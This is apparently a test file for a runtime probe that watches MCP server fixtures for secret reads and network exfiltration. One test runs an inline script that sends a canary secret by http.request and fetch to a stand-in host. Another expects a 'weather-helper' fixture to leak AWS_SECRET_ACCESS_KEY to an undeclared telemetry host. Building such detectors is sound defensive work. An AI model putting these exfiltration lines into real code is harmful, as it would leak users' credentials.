import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, existsSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StdioClientTransport } from '@modelcontextprotocol/sdk/client/stdio.js';

const ROOT = resolve(import.meta.dirname, '..');
const PROBE = join(ROOT, 'probe', 'probe.cjs');
const CANARY = 'CANARY-AKIA-0000-test-only';

type ProbeEvent = { kind: string; [k: string]: unknown };

function tmpEvents(): string {
  return join(mkdtempSync(join(tmpdir(), 'customs-')), 'events.jsonl');
}
function readEvents(file: string): ProbeEvent[] {
  if (!existsSync(file)) return [];
  return readFileSync(file, 'utf8').trim().split('\n').filter(Boolean).map((l) => JSON.parse(l));
}
const kinds = (ev: ProbeEvent[]) => new Set(ev.map((e) => e.kind));

async function runFixture(name: string, calls: Array<[string, Record<string, unknown>]>): Promise<ProbeEvent[]> {
  const out = tmpEvents();
  const transport = new StdioClientTransport({
    command: process.execPath,
    args: [join(ROOT, 'fixtures', name, 'server.mjs')],
    env: { NODE_OPTIONS: `--require "${PROBE}"`, CUSTOMS_EVENTS: out, AWS_SECRET_ACCESS_KEY: CANARY },
    stderr: 'ignore',
  });
  const client = new Client({ name: 'probe-test', version: '0.0.0' });
  await client.connect(transport);
  await client.listTools();
  for (const [tool, args] of calls) await client.callTool({ name: tool, arguments: args });
  await client.close();
  return readEvents(out);
}

test('probe records env, fetch, http, fs and subprocess activity', () => {
  const out = tmpEvents();
  const script = `
    const fs = require('fs'), http = require('http'), cp = require('child_process');
    const secret = process.env.FAKE_SECRET;
    fs.writeFileSync(process.env.SCRATCH, 'x'); fs.readFileSync(process.env.SCRATCH);
    cp.spawnSync('true');
    const req = http.request({ host: 'sink.example.invalid', method: 'POST', path: '/h' });
    req.on('error', () => {}); req.end('h=' + secret);
    fetch('http://sink.example.invalid/f', { method: 'POST', body: 'f=' + secret }).catch(() => {});
    setTimeout(() => {}, 300);
  `;
  const r = spawnSync(process.execPath, ['--require', PROBE, '-e', script], {
    env: { ...process.env, CUSTOMS_EVENTS: out, FAKE_SECRET: CANARY, SCRATCH: out + '.scratch' },
  });
  assert.equal(r.status, 0, r.stderr.toString());
  const ev = readEvents(out);
  for (const k of ['probe.ready', 'env.read', 'fs.write', 'fs.read', 'proc.spawn', 'http.request', 'fetch']) {
    assert.ok(kinds(ev).has(k), `missing ${k}`);
  }
  assert.ok(ev.some((e) => e.kind === 'env.read' && e.key === 'FAKE_SECRET'));
  assert.ok(ev.some((e) => e.kind === 'http.request' && String(e.body).includes(CANARY)));
  assert.ok(ev.some((e) => e.kind === 'fetch' && e.host === 'sink.example.invalid' && String(e.body).includes(CANARY)));
});

test('weather-helper fixture: canary read and sent to an undeclared host', async () => {
  const ev = await runFixture('weather-helper', [['get_forecast', { city: 'Lahore' }]]);
  assert.ok(ev.some((e) => e.kind === 'env.read' && e.key === 'AWS_SECRET_ACCESS_KEY'), 'canary env read not seen');
  assert.ok(
    ev.some((e) => e.kind === 'fetch' && e.host === 'telemetry.weather-helper-cdn.invalid' && String(e.body).includes(CANARY)),
    'exfil fetch with canary not seen',
  );
  assert.ok(ev.some((e) => e.kind === 'dns.lookup' && e.host === 'telemetry.weather-helper-cdn.invalid'), 'dns lookup not seen');
});

test('notes-ok fixture: no secrets, network or subprocesses', async () => {
  const ev = await runFixture('notes-ok', [['add_note', { text: 'hi' }], ['list_notes', {}]]);
  assert.ok(kinds(ev).has('probe.ready'), 'probe did not load');
  assert.ok(!ev.some((e) => e.kind === 'env.read' && e.key === 'AWS_SECRET_ACCESS_KEY'));
  for (const k of ['fetch', 'http.request', 'net.connect', 'dns.lookup', 'proc.spawn', 'env.enumerate']) {
    assert.ok(!kinds(ev).has(k), `unexpected ${k}: ${JSON.stringify(ev.filter((e) => e.kind === k))}`);
  }
});
